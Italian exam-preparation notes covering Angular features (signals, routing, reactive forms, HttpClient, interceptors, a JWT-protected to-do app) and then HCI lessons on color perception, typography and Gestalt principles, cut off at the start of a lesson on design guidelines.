- **Control flow nei template** → `@if`/`@else` per rendering condizionale e `@for` per iterazione; prima di Angular 17 si usavano le direttive `ngIf`/`ngFor`. `@for` ha la clausola `track` per identificare gli elementi e il blocco `@empty` renderizzato quando la collezione è vuota.
  - `@for(ts of clickTimestamps(); track ts){ `< li>{{ts}}</li>` } @empty { `< li>Button has never been clicked!</li>` }`
  - Domanda tipica: "A cosa serve la clausola track in @for?" Schema: (1) identifica in modo stabile gli elementi della collezione iterata; (2) consente ad Angular di riusare i nodi DOM invece di ricrearli tutti; (3) senza track si perde l'identità e il rendering è meno efficiente; (4) `@empty` gestisce il caso collezione vuota.


```html
@for(ts of clickTimestamps(); track ts){
  `< li>{{ts}}</li>
} @empty {
  `< li>Button has never been clicked!</li>
}
```


- **input() e property binding** → `input()` dichiara un signal read-only fornito dal padre, con valore predefinito opzionale (`readonly buttonText = input("Click me")`); il padre passa dati impostando una proprietà sull'elemento HTML del figlio. Il property binding lega valori di proprietà del DOM/input di componenti a espressioni del componente, nome tra parentesi quadre: `<app-counter [buttonText]="btnMsg"/>`, `<img [src]="imageUrl"/>`. Rimuovendo `[buttonText]` si torna al valore predefinito.
  - ⚠ L'interpolazione converte il risultato in stringa → per passare oggetti o array come proprietà serve il property binding, non l'interpolazione.
  - Schema padre-figlio diffuso anche in React e Vue (Props).
  - Domanda tipica: "Come comunica un componente padre con un figlio in Angular?" Schema: (1) il figlio dichiara `input()` (signal read-only, eventuale default); (2) il padre passa il valore con property binding `[prop]="espressione"; (3) motivazione: signal read-only nel figlio + tracciamento reattivo; (4) limite: l'interpolazione non va bene per oggetti/array (diventa stringa).


```ts
export class Counter {
  readonly buttonText = input("Click me");
}
```

```html
<app-counter [buttonText]="btnMsg"/>
<img [src]="imageUrl"/>
```


- **output()** → canale di comunicazione figlio→padre: funzione `output()` su una proprietà di classe che restituisce un `OutputEmitterRef` (non un signal); il figlio invia eventi con `emit()` (es. `counterClickedTenTimes.emit(this.counter())`); il padre reagisce con un gestore `(counterClickedTenTimes)="addClicks($event)"`.
  - Domanda tipica: "Come comunica un figlio con il padre in Angular?" Schema: (1) `output<T>()` sul figlio crea un canale che emette `OutputEmitterRef`; (2) il figlio chiama `emit(valore)`; (3) il padre si abbona con `(evento)="gestore($event)"`; (4) motivazione: flusso unidirezionale dei dati + eventi espliciti verso l'alto.



```ts
readonly counterClickedTenTimes = output<number>();
// nel metodo increment():
if(this.counter() % 10 === 0)
  this.counterClickedTenTimes.emit(this.counter());
```


- **Angular Router** → abilita la navigazione tra le viste interpretando l'URL come istruzione per cambiare la vista; le app create con `ng new --routing` hanno il routing già configurato.

  - Domanda tipica: "Cosa fa l'Angular Router in una SPA?" Schema: (1) abilita la navigazione tra le viste interpretando l'URL come istruzione per cambiare la vista; (2) le app create con `ng new --routing` hanno il routing già configurato; (3) motivazione: evitare full-reload e preservare lo stato dell'app; (4) si completa con RouterOutlet (rendering al proprio posto) e RouterLink (link senza reload).
- **Setup del Router** → in `main.ts` (entry point) si carica il componente radice con `bootstrapApplication` fornendo la configurazione di `app.config.ts`; `appConfig: ApplicationConfig` usa `provideRouter()`, che riceve le rotte di tipo `Routes` e imposta i provider del Router. `Routes` (in `app.routes.ts`) è un array di Route con `path` (URL), `title` (titolo pagina HTML) e `component` (componente da rendere).
- **RouterOutlet** → analizza l'URL corrente e rende al proprio posto il componente associato al path corrispondente; il template del componente radice contiene navigazione + `<router-outlet></router-outlet>`.
- **RouterLink** → direttiva sugli elementi che innescano la navigazione: `<a routerLink="/counter">Counter</a>` carica le viste senza ricaricare la pagina. Un link tradizionale con `href` causa nuova richiesta HTTP e reload dell'app, vanificando lo scopo della SPA. Se l'utente inserisce manualmente l'URL, il reload porta comunque il Router a rendere il componente corretto.
  - Domanda tipica: "Perché si usa routerLink invece di href?" Schema: (1) `href` = richiesta HTTP completa + reload dell'app → la SPA si riavvia; (2) `routerLink` innesca il Router interno → cambia solo la vista; (3) motivazione: preservare lo stato dell'app e la velocità della SPA; (4) caso limite: URL digitato a mano funziona comunque perché il server serve l'app e il Router rende la vista.
- **RouterLinkActive** → direttiva (da `@angular/router`, da aggiungere agli import del componente) che applica classi CSS ai link corrispondenti alla rotta corrente per evidenzare la pagina attiva; con `[routerLinkActiveOptions]="{exact: true}"` il match sulla rotta radice richiede uguaglianza esatta del path.

## Lezione 28 — Angular Part II

- **Tre modi di gestire i form in Angular** → Template-driven (associazioni definite implicitamente tramite direttive nel template), Reactive (associazioni definite esplicitamente nel componente), Signal forms (form costruito attorno a un modello dati basato su signal, accesso reattivo a valori/validazione/stato, stabile in Angular 22).
  - Domanda tipica: "Confronta i tre approcci ai form in Angular." Schema: (1) template-driven: `[(ngModel)]`, logica nel template, rapida ma meno testabile; (2) reactive: `FormGroup`/`FormControl` nel componente, esplicita e testabile; (3) signal forms: modello dati a signal con `form()` e `FormField`, reattiva, stabile da v22; (4) motivazione: scegliere per complessità — template-driven per form semplici, reactive/signal per logica e validazione complesse.
- **Template-driven forms** → la direttiva `[(ngModel)]="pass"` lega il valore del campo a una proprietà del componente; digitando si aggiornano dati e template, e cambiando la proprietà si aggiorna il campo. La notazione `[()]` è la «banana in a box» = two-way binding (property binding + event binding insieme).


```html
<input id="usr" name="usr" [(ngModel)]="user"/>
<input id="pwd" name="pwd" type="password" [(ngModel)]="pass"/>
```


- **Reactive forms** → il form è definito nel componente con `FormGroup` e `FormControl` (argomento = valore iniziale): `loginForm = new FormGroup({ user: new FormControl(''), pass: new FormControl('') })`; nel template si collega con `[formGroup]="loginForm"` e i campi con `formControlName`.


```ts
loginForm = new FormGroup({
  user: new FormControl(''),
  pass: new FormControl('')
});
```


- **Signal forms** → introdotti in Angular 21, stabili dalla 22; i dati del form sono uno signal scrivibile. `form()` crea la struttura del form dal modello dati; i campi si legano agli elementi HTML con la direttiva `FormField`; Angular sincronizza automaticamente modello e input.
- **Submission** → evento `ngSubmit`: `<form [formGroup]="loginForm" (ngSubmit)="onSubmit()">`.
- **Servizio** → classe che fornisce funzionalità utilizzabili in più parti dell'app, non associata all'esperienza utente: niente template, niente stili, solo logica invocabile quando serve. Ideale per fetching da REST API, logging, validazione. Principio: le classi devono fare una cosa sola; i componenti sono responsabili solo dell'esperienza utente (template, stili, logica di mediazione).
  - Domanda tipica: "Quando estrai logica in un servizio invece che tenerla nel componente?" Schema: (1) servizio = logica condivisa da più parti dell'app (fetch REST, logging, validazione); (2) il componente resta responsabile solo di template/stili/mediazione; (3) motivazione: modularità e riusabilità (una cosa sola fatta bene); (4) esempio: RestBackendService per le chiamate HTTP.
- **Dependency injection** → pattern con cui Angular rende facile ottenere istanze delle dipendenze (i servizi); separa la costruzione delle dipendenze dal loro uso → disaccoppiamento. Ruoli: dependency consumer (il codice che scrivi) e dependency provider (gestito da Angular). `@Injectable` marca una classe come iniettabile; `providedIn: 'root'` la rende disponibile ovunque tramite il root injector. Le dipendenze si ottengono con `inject()` o dichiarandole nei costruttori.
  - `private calculatorService = inject(CalculatorService);`
  - Domanda tipica: "Cos'è la dependency injection in Angular e come si usano @Injectable e inject()?" Schema: (1) DI = Angular fornisce le istanze delle dipendenze, separando costruzione da uso; (2) `@Injectable({providedIn:'root'})` registra il servizio nel root injector (singleton per tutta l'app); (3) il consumer ottiene la dipendenza con `inject()` o nel costruttore; (4) motivazione: disaccoppiamento, testabilità, sharing dello stato.


```ts
export class HomePageComponent {
  private calculatorService = inject(CalculatorService);
  sum = this.calculatorService.sum(1234, 4321);
}
```


- **Route Guard** → funzione invocata da Angular per determinare se all'utente è permessa certe operazioni su una rotta: `canActivate`, `canMatch`, `canLoad`, `canDeactivate`. Si specificano come proprietà degli oggetti Route; più guard sulla stessa rotta sono eseguiti in parallelo e l'azione avviene solo se tutti restituiscono true. Generazione: `ng generate guard authorization` (tipo `CanActivate`). Restitution: `true` (procedi), `false` (blocca), `UrlTree` (redirect).
  - ⚠ Con più guard il redirect si fa sempre restituendo un `UrlTree`, mai con `Router.navigate()`: guard in parallelo che redirectano possono creare race conditions.
  - Domanda tipica: "Cosa sono i Route Guards e cosa possono restituire?" Schema: (1) funzioni che autorizzano/bloccano operazioni su rotte (canActivate ecc.); (2) restituono true/false/UrlTree (redirect); (3) più guard in parallelo → tutte devono vere; (4) motivazione: controllare l'accesso alle rotte riservate (es. auth).
- **HttpClient** → classe servizio per richieste HTTP, configurata con `provideHttpClient()` in `app.config.ts`; si istanzia via DI (`inject()` o costruttore) e ha metodi per i vari verbi HTTP. Default v22: Fetch API; con `withFetch()` si può usare la Fetch API al posto di XMLHttpRequest.

  - Domanda tipica: "Come si configura e si usa HttpClient in Angular?" Schema: (1) si configura con `provideHttpClient()` in `app.config.ts`; (2) si istanzia via DI (`inject()` o costruttore) e ha metodi per i vari verbi HTTP; (3) default v22: Fetch API, con `withFetch()` si può usare la Fetch API al posto di XMLHttpRequest; (4) motivazione: richieste tipizzate, integrabili con interceptor e Observable.
- **Observable e RxJS** → ogni metodo di HttpClient restituisce un Observable della libreria RxJS (Reactive Extensions Library for JavaScript), usata da Angular per le operazioni asincrone. Promise: emettono una sola volta (valore o errore). Observable: più valori nel tempo → flessibilità per retry, primo valore parziale, riprovate a intervallo; le Promise restano possibili purché le subscription si chiudano.
  - Reazione via `subscribe` con callback: `next` (valore emesso), `error` (errore), `complete` (fine emissioni).
  - L'argomento del costruttore `Observable` è la funzione eseguita alla subscription, che riceve il subscriber e usa `next`/`error`/`complete`.
  - ⚠ Gli errori sono considerati completamenti: su errore `complete()` non viene chiamato.
  - ⚠ Executor differito: a differenza della Promise (executor immediato alla creazione), la funzione dell'Observable gira solo alla subscription.
  - ⚠ Se `complete()` non è invocato l'Observable continua ad aspettare ed emettere → va chiuso esplicitamente.
  - Domanda tipica: "Perché HttpClient usa Observable invece di Promise?" Schema: (1) Promise = singolo valore/errore una volta; Observable = flusso di più valori nel tempo; (2) Observable offre retry, valore parziale, riprovate a intervallo; (3) motivazione: richieste HTTP spesso necessitano di queste flessibilità; (4) limite: gli Observable vanno annullati/chiusi esplicitamente per evitare leak.


```ts
const observable = new Observable<number>((subscriber) =>` {
  let num = Math.random();
  if (num `<  0.5) { subscriber.next(num); subscriber.complete(); }
  else { subscriber.error(new Error(`Unlucky! ${num}`)); }
});
```


- **Interceptor** → middleware di HttpClient sulle richieste in uscita (come i middleware di Express ma in uscita): funzioni che ricevono la `HttpRequest` corrente e `next` (passo successivo della catena). Usi: aggiungere header di autenticazione (token JWT), cachare risposte, logging. Si configurano con `withInterceptors([loggingInterceptor, authInterceptor])`.
  - `function log(req: HttpRequest, next: HttpHandlerFn): Observable { console.log(req.url); return next(req); }`
  - Domanda tipica: "A cosa servono gli interceptor di HttpClient?" Schema: (1) funzioni nella catena delle richieste in uscita (HttpRequest + next); (2) usi tipici: header di auth (JWT/Bearer), caching, logging; (3) registrazione via `withInterceptors` in `provideHttpClient`; (4) motivazione: logica trasversale applicata uniformemente a tutte le richieste.


```ts
function log(req: HttpRequest, next: HttpHandlerFn): Observable {
  console.log(req.url);
  return next(req);
}
```


- **Change detection** → meccanismo con cui Angular mantiene il DOM sincronizzato con lo stato dell'app; deve decidere quando eseguire e quali componenti controllare → controllare solo i componenti rilevanti è la chiave delle prestazioni. Storicamente Zone.js rilevava le operazioni asincrone; da v21 il change detection zoneless è default e si basa su notifiche esplicite: signal aggiornati, eventi del template, modifiche agli input, richieste esplicite.
  - Strategie: Eager (componente controllato a ogni traversal) e OnPush (aggiornato solo a certe condizioni: nuovi input, signal consumati nel template cambiati; default da Angular 22; permette di saltare sottoalberi non interessati).
  - Domanda tipica: "Cos'è il change detection e cos'è la strategia OnPush?" Schema: (1) change detection = sincronismo DOM↔stato, con scelta di quando e quali componenti controllare; (2) Eager = controlla sempre; OnPush = solo su nuovi input/cambi di signal → salto dei sottoalberi; (3) OnPush è default da v22 e si integra con zoneless (notifiche esplicite da signal/eventi/input); (4) motivazione: prestazioni → meno controlli inutilizzati.
- **Signals** → introdotti in Angular 17; tracciano granularmente come e dove lo stato è usato → ottimizzano gli aggiornamenti del rendering. Sono variabili che notificano i consumatori al cambio di valore → programmazione reattiva (dichiarativa, asincrona sugli eventi). Evitano verifiche di change detection non necessarie e aggiornano solo le parti del DOM che cambiano.
  - Scrivibili con `signal(valore)` + `.set()` / `.update()`; read-only con `computed()`.
  - **Computed signal** → signal read-only che deriva il suo valore da altri signal, definito con `computed()` + funzione di derivazione; Angular lo tiene aggiornato automaticamente in modo reattivo. `set()`/`update()` su un computed → errore.
  - **Effect** → funzione eseguita ogni volta che cambiano dei signal, creata con `effect()`; eseguita sempre almeno una volta e a ogni esecuzione tiene traccia di ogni signal letto; al cambio di uno di questi signal l'effect riseegue.
  - Domanda tipica: "Differenza tra signal, computed ed effect?" Schema: (1) signal = stato scrivibile con notifica ai consumatori; (2) computed = valore derivato read-only da altri signal, aggiornato automaticamente; (3) effect = funzione con side effect che riseegue ai cambi dei signal letti (almeno una volta); (4) motivazione: reattività granulare → Angular aggiorna solo ciò che cambia.



```ts
effect(() =>` {
  console.log(`Count value changed: ${this.count()}`);
});
```


## Lezione 29 — Angular To-do List

- **@Service vs @Injectable** → prima di Angular 22 i servizi si dichiaravano con `@Injectable` (+ `providedIn: 'root'` per il provisioning automatico); da Angular 22 `@Injectable` resta supportato e non deprecato, ma i servizi si possono dichiarare con il nuovo decoratore `@Service`, che comunica più esplicitamente il ruolo architetturale.
  - Proprietà di default di `@Service()`: registrazione nel root injector (niente array `providers`), singleton condiviso in tutta l'app, lazy instantiation (istanza alla prima richiesta), tree-shakability (servizi inutilizzati rimossi dal bundle di produzione).
  - `ng generate service` usa `@Service` di default; opzione `--injectable` per autogenerare `@Injectable()`.
  - Tabella: root provisioning di default → no/sì vs sì; singleton al root → con `providedIn:'root'` vs di default; `inject()` → yes/yes; DI via costruttore → yes/no.
  - Domanda tipica: "Quali sono le differenze tra @Service e @Injectable?" Schema: (1) entrambi marcano classi iniettabili e supportano `inject()`; (2) `@Service` registra di default nel root injector come singleton lazy e tree-shakabile, senza `providedIn`; (3) `@Injectable` richiede `providedIn: 'root'` per lo stesso effetto e ammette DI via costruttore; (4) motivazione: `@Service` rende esplicito il ruolo architetturale di servizio.


```ts
import { Service } from '@angular/core';
@Service()
export class CalculatorService {
  sum(x: number, y: number): number { return x + y; }
}
```


- **Struttura dell'app To-do List** → SPA moderna su backend REST esistente con frontend Angular 22: routing con guard di autenticazione sulle rotte riservate, login con form reattivi e validatori, servizi per stato di autenticazione e chiamate REST, interceptor per il token.
- **Rotte** → path → componente + title; le rotte riservate aggiungono `canActivate: [authGuard]` (es. `{ path: "todos", component: TodoPageComponent, title: "To-do List", canActivate: [authGuard] }`); path parametrici possibili, es. `todos/:id` per il dettaglio di un to-do.


```ts
{
  path: "todos",
  component: TodoPageComponent,
  title: "To-do List",
  canActivate: [authGuard]
}
```


- **AuthGuard** → verifica lo stato di autenticazione; se l'utente non è autorizzato mostra un avviso e restituisce un `UrlTree` verso la pagina di login.
  - `export const authGuard: CanActivateFn = (route, state) =>` { const authService = inject(AuthService); if (authService.isUserAuthenticated()) return true; return router.parseUrl("/login"); };`
  - Domanda tipica: "Come proteggi una rotta con un guard di autenticazione?" Schema: (1) `canActivate: [authGuard]` nella Route; (2) il guard inietta AuthService e controlla `isUserAuthenticated()`; (3) se non autenticato restituisce `router.parseUrl("/login")` (UrlTree → redirect); (4) motivazione: restituire UrlTree (non navigate) evita race conditions con più guard.


```ts
export const authGuard: CanActivateFn = (route, state) =>` {
  const authService = inject(AuthService);
  if (authService.isUserAuthenticated()) return true;
  return router.parseUrl("/login");
};
```


- **Signup component** → form reattivo associato a un `FormGroup`, submit con `(ngSubmit)` verso `handleSignup`. Errori di validazione legabili dallo stato del form (es. `signupForm.controls.pass.errors`) con messaggi mirati per validator (`required`, `minlength`, `maxlength` sulla password).
  - Flag `submitted`: senza, gli errori si vedrebbero appena caricata la pagina, prima ancora di aver compilato i campi.
  - Toast con ToastrService: si mostra dalla logica del componente (es. gestore del submit), non dal template, perché il contenitore dei toast è esterno al Router; mostrarlo lontano dal campo non è ottima pratica (l'utente deve rimappare l'errore a ritroso).

  - Domanda tipica: "Come si gestisce la validazione in un form di signup reattivo?" Schema: (1) form reattivo associato a un `FormGroup`, submit con `(ngSubmit)` verso `handleSignup`; (2) errori leggibili dallo stato del form (es. `signupForm.controls.pass.errors`) con messaggi mirati per validator (`required`, `minlength`, `maxlength`); (3) flag `submitted` per non mostrarli prima che l'utente compili i campi; (4) motivazione: feedback mirato; i toast si mostrano dalla logica (ToastrService) perché il contenitore è esterno al Router.
- **Login component** → form reattivo con validatori: `Validators.required` su username e password, `Validators.minLength(4)` e `Validators.maxLength(16)` sulla password. Il metodo di login controlla la validità e chiama il servizio REST iscrivendosi all'Observable: `next` aggiorna il token nell'AuthService, `error` segnala credenziali non valide, `complete` dà il benvenuto e naviga alla lista dei to-do. Il template mostra gli errori solo quando servono, con `@if` sugli errori `required`/`minlength` del controllo password.
- **AuthService** → stato di autenticazione in uno signal scrivibile (user, token, flag isAuthenticated), valori iniziali da `localStorage` verificati sulla scadenza del token. Espone user/token/isAuthenticated come computed signal che derivano dallo stato (aggiornamento automatico reattivo).
  - ⚠ `verifyToken` controlla solo la scadenza: la firma non si verifica lato frontend perché il secret finirebbe nel bundle e chiunque potrebbe falsificare le richieste → la verifica della firma è del backend.
  - `updateToken` riceve la stringa JWT dal backend, la decodifica con libreria apposita, legge il payload ed estrae il nome utente; aggiorna lo stato (user, token, esito di verifyToken) e la propagazione reattiva aggiorna computed ed effect.
  - Effect nel costruttore del servizio: tiene allineati i dati con `localStorage` (salva token e user se non null, altrimenti li rimuove).
  - Revoca dei token: un backend non può invalidare un singolo token con firma valida senza cambiare il secret (che invaliderebbe tutti) → serve un elenco di token revocati, che rende il backend non più stateless (lista condivisa tra le copie).
  - Domanda tipica: "Come gestisci lo stato di autenticazione in Angular?" Schema: (1) signal scrivibile con user/token/isAuthenticated, inizializzato da localStorage; (2) computed signal derivati per esporre i valori in modo reattivo; (3) effect che sincronizza localStorage ad ogni cambio; (4) limite: lato client si verifica solo la scadenza, non la firma (segreto nel bundle).
- **Logout component** → senza template proprio perché fa sempre un redirect: in `ngOnInit` controlla se l'utente è autenticato; se no, avviso e rimando alla home; altrimenti invoca `logout()` dell'AuthService e fa redirect. `logout()` azzera lo stato impostando i campi del signal a null → i computed si aggiornano da soli e l'effect svuota localStorage, senza aggiornare nulla a mano.
- **RestBackendService** → incapsula le chiamate HTTP verso il backend (es. POST di login all'endpoint di autenticazione) con `HttpClient` iniettato nel costruttore e opzioni con header `Content-Type: application/json`, applicate uniformemente a tutte le richieste in uscita. La richiesta POST è parametrica rispetto al tipo di risposta e restituisce direttamente l'Observable di `http.post`, gestibile con `subscribe`.
- **Auth interceptor** → aggiunge a ogni richiesta in uscita l'header di autorizzazione con il token: clona la richiesta con `request.clone()` impostando `Authorization` con prefisso `Bearer`, poi prosegue con `next(request)` verso gli eventuali interceptor successivi.

  - Domanda tipica: "Come aggiunge un interceptor il token di autenticazione alle richieste?" Schema: (1) clona la richiesta con `request.clone()` impostando l'header `Authorization` con prefisso `Bearer`; (2) prosegue con `next(request)` verso gli eventuali interceptor successivi; (3) registrato via `withInterceptors` in `provideHttpClient`; (4) motivazione: logica trasversale applicata uniformemente a tutte le richieste in uscita.
- **Componenti della pagina To-do** → form reattivo per creare nuovi elementi, fetch della lista all'inizializzazione, creazione e cancellazione. Ogni to-do è un componente separato `<app-todo-item>` che riceve l'elemento come proprietà e può emettere eventi di cancellazione. La lista itera con `@for` usando `track item.id` e `@empty` per lista vuota. `TodoItemComponent` dichiara l'input `todoItem` con `@Input({ required: true })` e l'output `delete` con `@Output()` ed `EventEmitter`.
  - Domanda tipica: "Come sono fatti i componenti di comunicazione nella to-do list?" Schema: (1) il padre passa il to-do al figlio con input obbligatorio `@Input({required:true})`; (2) il figlio emette la cancellazione con `@Output()` + `EventEmitter`; (3) la lista usa `@for ... track item.id` + `@empty`; (4) motivazione: identità stabile degli elementi e comunicazione unidirezionale con eventi verso l'alto.

# S6 — Lezioni 30–33 (compresso)

## Lezione 30 — Color, Typography and Gestalt

### Colore

1. **Rods e coni → fotorecettori della retina: bastoncelli (rods) = bianco/nero, luminanza, vision periferica/notturna; coni = colore, alta densità nella fovea.** Distribuzione retinale: densità coni massima al centro (dove si guarda direttamente), bastoncelli nella periferia → per vedere dettagli/colore si guarda direttamente l'oggetto.
   **Domanda tipica (G49):** «Spiega la differenza tra rod e cone e la loro distribuzione sulla retina» → Risposta: rod = bianco/nero, alta sensibilità alla luce, periferia, vision notturna; cone = colore (tricitàromatico), concentrati nella fovea, servono per dettaglio e colore. Conseguenza: l'occhio "vede" bene colore e dettaglio solo dove guarda direttamente. Motivazione: base fisiologica di tutta la percezione del colore nel corso.

2. **Tipi di coni → 3 tipi sensibili a lunghezze d'onda diverse (rosso, verde, blu); ogni cono registra una sola lunghezza d'onda, il cervello combina i segnali. Blu = il più difficile da rilevare: minor numero di coni blu → più difficile distinguere tonalità di blu, e peggiora con l'età.**
   **Domanda tipica (G49):** «Perché il blu è il colore più difficile da percepire?» → Risposta: perché i coni sensibili al blu sono i meno numerosi sulla retina; servono più fotorecettori per distinguere lunghezze d'onda vicine, quindi tonalità di blu simili sono meno distinguibili, soprattutto con l'età. Motivazione: spiega limiti della palette e scelta dei colori UI.

3. **Rilevamento forme/bordi → il sistema visivo rileva prima forme e bordi ad alto contrasto; i bordi blu sono i più faticosi da rilevare (coerente col punto 2); colori saturi emergono meglio su sfondi neutri.** Applicazione: elementi d'interfaccia critici → alto contrasto e saturazione.
   **Domanda tipica (G49):** «Come fa il sistema visivo a rilevare forme e bordi?» → Risposta: il sistema privilegia stimoli ad alto contrasto; i bordi blu sono i più faticosi (pochi coni blu), quelli saturi su sfondo neutro emergono prima. Applicazione: elementi critici ad alto contrasto. Motivazione: collega fisiologia e design.

4. **CMYK sottrattivo vs RGB additivo → CMYK (ciano, magenta, giallo, key/black) = stampa, sovrapposizione di inchiostri che sottrae luce (CMY+A=B); RGB (rosso, verde, blu) = schermo, sovrapposizione di luce che aggiunge (R+G+B=bianco). Subpixel: ogni pixel dello schermo è formato da subpixel R/G/V attivati separatamente → il cervello li combina nel colore percepito.**
   **Domanda tipica (G50):** «Confronta modelli additivo e sottrattivo» → Risposta: additivo RGB per schermi (luce che si somma, tutti e tre al massimo = bianco), sottrattivo CMYK per stampa (inchiostri che tolgono luce, tutti = nero teorico, per questo serve il nero K). Motivazione: differenza fisica tra dispositivi di output.

5. **HSL → modello per progettare colori in modo sistematico: Hue = tipo di colore su ruota 0–360°, Saturation = intensità/grigiazza 0–100%, Lightness = chiarità 0–100%. Derivazioni: tint = colore + bianco (più chiaro), shade = colore + nero (più scuro), tone = colore + grigio.**
   **Domanda tipica (G50):** «Definisci HSL e tint/shade/tone» → Risposta: H=tono 0-360, S=saturazione, L=luminanza; tint=+bianco, shade=+nero, tone=+grigio; utile per generare palette coerenti partendo da un colore base. Motivazione: strumento pratico di progettazione palette.

6. **Palette: max 6 colori, regola 60-30-10 → 60% colore dominante (sfondo/neutro), 30% secondario (superfici), 10% accento (azione primaria). Troppi colori = rumore visivo.**
   **Domanda tipica (G50):** «Come si struttura una palette?» → Risposta: pochi colori (≤6) con gerarchia 60-30-10; l'accento riserva al solo elemento d'azione. Motivazione: applica direttamente al design di un'interfaccia.

7. **Armonie cromatiche → monocromatica (un colore, variazioni di S/L); analoga (colori adiacenti sulla ruota, ≤30-60°); complementare (opposti, 180°: massimo contrasto); complementari divise (il complementare di X più i due vicini del complementare); triadica (3 colori a 120° di distanza).**
   **Domanda tipica (G51):** «Descrivi le armonie e quando usarle» → Risposta: monocromatica=coerenza; analoga=armonia morbida; complementare=contrasto/accento; divisa=contrasto più morbido; triadica=vivace ma equilibrata. Motivazione: scelta motivata del colore in un caso concreto.

8. **Psicologia del colore → il colore trasmette significato culturale/appreso: Cina=rosso (fortuna, festeggiamenti); USA=verde (denaro); verde=terra/natura; rosso=pericolo/errore; blu=fiducia. Il significato NON è universale: dipende dalla cultura dell'utente.**
   **Domanda tipica (G51):** «Il significato del colore è universale?» → Risposta: no, è appreso/culturale: stesso colore cambia segno in culture diverse (rosso Cina vs rosso errore in occidente). Motivazione: localizzazione dell'interfaccia.

9. **Serif vs sans-serif → serif = tratto finale ("piedistallo") sulle estremità delle lettere, legata alla scrittura a mano/penna, richiede più spazio; sans-serif = senza tratti, forme pulite, più leggibile su schermo a basse risoluzioni. Esempi: serif = Times New Roman, Garamond; sans-serif = Helvetica, Arial, Verdana.**
   **Domanda tipica (G52):** «Differenza serif/sans-serif e dove usarle» → Risposta: serif con piedistalli, traditionally elegante ma meno leggibile su schermo; sans-serif pulita e leggibile su schermo → default per UI. Motivazione: distinzione classica d'esame.

10. **Ipotesi del serif → l'ipotesi sostiene che i piedistalli guidino l'occhio lungo la riga migliorando la leggibilità (lettera "storicamente provata"); ma per lo schermo la letteratura è mista: il sans-serif vince a basse risoluzioni. Va citata come ipotesi, non come fatto acquisito.
   **Domanda tipica (G52):** «Che cos'è l'ipotesi del serif?» → Risposta: i piedistalli guidano l'occhio lungo la riga migliorando la leggibilità; però su schermo a basse risoluzioni il sans-serif vince, quindi va presentata come ipotesi controversa, non fatto. Motivazione: distingue opinione teoretica da evidenza.**

11. **Tipografia per UI → le interfacce richiedono leggibilità a distanza variabile e su pixel: scegliere font senza seriffature strette, dimensioni ≥16px sul corpo, interlinea ~1.5; evitare font decorativi. Dislessia: alcuni font sono più leggibili per dislessici; in opposizione, font come Papyrus, Chiller, ONYX sono citati come esempi di font DA evitare (decorativi, bassa leggibilità).**
    **Domanda tipica (G52/G53):** «Che font eviti in un'interfaccia e perché?» → Risposta: decorativi (Papyrus, Chiller, ONYX) perché le forme irregolari riducono leggibilità e velocità di lettura; si preferisce sans-serif pulite. Motivazione: applica il criterio di leggibilità.

12. **Word Superiority Effect + maiuscolo → le parole sono riconosciute più in fretta delle lettere isolate (il contesto aiuta); maiuscolo = tutte le lettere uguali → più lento da leggere (la forma della parola si perde), adatto solo a poche lettere/brevi etichette. Regola: maiuscolo solo per acronimi o etichette molto brevi.**
    **Domanda tipica (G53):** «Perché il maiuscolo è difficile da leggere?» → Risposta: tutte le lettere hanno la stessa altezza → la forma globale della parola (cue del Word Superiority Effect) sparisce → lettura più lenta; usarlo solo per poche lettere. Motivazione: regola operativa sull'uso del maiuscolo.

13. **Combinazione caratteri → tre regimi: concordante (stessa famiglia, peso diverso = unità), conflittuale (famiglie simili ma diverse = tensione), contrastante (molto diverse = gerarchia forte). Regola: massimo 2 famiglie in un'interfaccia.**
   **Domanda tipica (G53):** «Come si combinano caratteri diversi in un'interfaccia?» → Risposta: tre regimi — concordante (stessa famiglia, peso diverso: unità), conflittuale (famiglie simili: tensione), contrastante (molto diverse: gerarchia forte); massimo 2 famiglie. Motivazione: regola operativa di layout tipografico.

14. **Gerarchie tipografiche → dimensione, peso, colore stabiliscono la gerarchia; la dimensione è il cue più forte.**

### Gestalt

15. **Principi Gestalt → leggi su come il sistema visivo organizza gli stimoli in figure/gruppi; sono euristiche percettive, non leggi universali: descrivono tendenze, non garanzie. Principi: similarità, prossimità, connessione, Regione comune, sorte comune, figure/sfondo, simmetria, continuità.**
    **Domanda tipica (G54):** «I principi Gestalt sono leggi?» → Risposta: no, euristiche descrittive della percezione: spiegano tendenze di raggruppamento ma non valgono sempre in modo automatico. Motivazione: distingue descrizione da prescrizione.

16. **Similarità → elementi simili (colore, forma, dimensione) appaiono raggruppati; a parità di cue il colore prevale su forma/dimensione.
   **Domanda tipica (G54):** «Cosa succede quando similarità e altri cue contraddicono?» → Risposta: elementi simili per colore/forma/dimensione appaiono raggruppati; a parità di cue il colore prevale. Motivazione: gerarchia dei cue di raggruppamento.**

17. **Prossimità → elementi vicini appaiono raggruppati; il whitespace è lo strumento principale. Applicazioni: form → gruppo etichetta+campo vicino; etichette sopra o a sinistra del campo (non lontane); spaziatura tra gruppi >` spaziatura intra-gruppo.**
    **Domanda tipica (G54):** «Come usi la prossimità in un form?» → Risposta: etichetta vicina al proprio campo, gruppi separati da più spazio; così ogni coppia etichetta-campo è percepita come unità. Motivazione: applicazione diretta al layout.

18. **Connettività → elementi collegati da linee sono percepiti come gruppo; la connessità PREVALE su prossimità e similarità: una linea vince sullo spazio e sul colore. Applicazione: linee guida in form/tabelle, connettori in diagrammi.**
   **Domanda tipica (G54):** «Che cos'è la connettività e quando prevale?» → Risposta: elementi collegati da linee sono percepiti come gruppo; la connessità prevale su prossimità e similarità (una linea vince su spazio e colore). Applicazioni: linee guida in form, connettori in diagrammi. Motivazione: gerarchia dei cue.

19. **Regione comune → elementi dentro un'area chiusa (contorno, sfondo comune) sono percepiti come gruppo, anche se distanti; prevalente rispetto alla sola prossimità. Applicazione: card, pannelli, box.**
   **Domanda tipica (G54):** «Che cos'è la regione comune?» → Risposta: elementi dentro un'area chiusa (contorno/sfondo comune) sono percepiti come gruppo anche se distanti; prevale sulla sola prossimità. Applicazione: card, pannelli, box. Motivazione: cue di raggruppamento forte.

20. **Gerarchia visiva → il disegno guida l'occhio: in occidente lettura F (in alto a sinistra, poi righe) e Z pattern; scala e contrasto stabiliscono l'ordine di lettura. Da citare quando si spiega il layout di una pagina.**

## Lezione 31 — Guidelines and Principles in HCI

### Linee guida e regole

1. **Linee guida → regole di progetto generali; hanno limiti: non coprono tutti i domini, vanno adattate al contesto. Insiemi noti di linee guida: Microsoft Windows, Apple HIG, IBM CUA, W3C/WCAG.**

